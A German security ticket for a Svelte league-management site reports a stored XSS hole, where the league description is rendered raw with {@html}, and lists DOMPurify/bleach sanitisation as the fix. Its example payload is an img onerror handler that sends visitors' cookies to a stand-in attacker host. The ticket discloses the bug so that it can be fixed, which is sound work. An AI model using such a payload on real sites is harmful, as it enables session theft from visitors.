# TICKET-20260527-SEC001: XSS in öffentlicher Liga-Beschreibung

**Datum:** 2026-05-27
**Typ:** Security
**Priorität:** Hoch
**Status:** Open

## Beschreibung

Die Liga-Beschreibung wird auf der öffentlichen Liga-Detailseite direkt als HTML gerendert:

```svelte
<!-- frontend/src/routes/ligen/[liga_id]/+page.svelte:236 -->
<div class="rich-content">{@html liga.beschreibung}</div>
```

`{@html}` deaktiviert Sveltes automatisches Escaping. Da die Beschreibung über den WYSIWYG-Editor (TipTap) gespeichert wird und nur durch die Berechtigung `wettkampf.change_liga` geschützt ist, kann ein Ligaleiter beliebigen HTML/JavaScript-Code einschleusen, der dann bei **jedem anonymen Besucher** der Liga-Seite ausgeführt wird (Stored XSS).

## Beispiel-Payload
```html
<img src=x onerror="document.location='https://angreifer.de/steal?c='+document.cookie">
```

## Akzeptanzkriterien

- Die Beschreibung wird vor der Ausgabe mit `DOMPurify` (Frontend) oder `bleach` (Backend) bereinigt
- Script-Tags, Event-Handler (`onerror`, `onload`, etc.) und `javascript:`-URLs werden entfernt
- Legitime Formatierungen (fett, kursiv, Überschriften, Listen) bleiben erhalten

---
## Claude's Notizen / Ausführung
*(Claude, bitte dokumentiere hier deine Lösungsansätze und ändere den Status oben auf 'In Progress' und am Ende auf 'Done')*
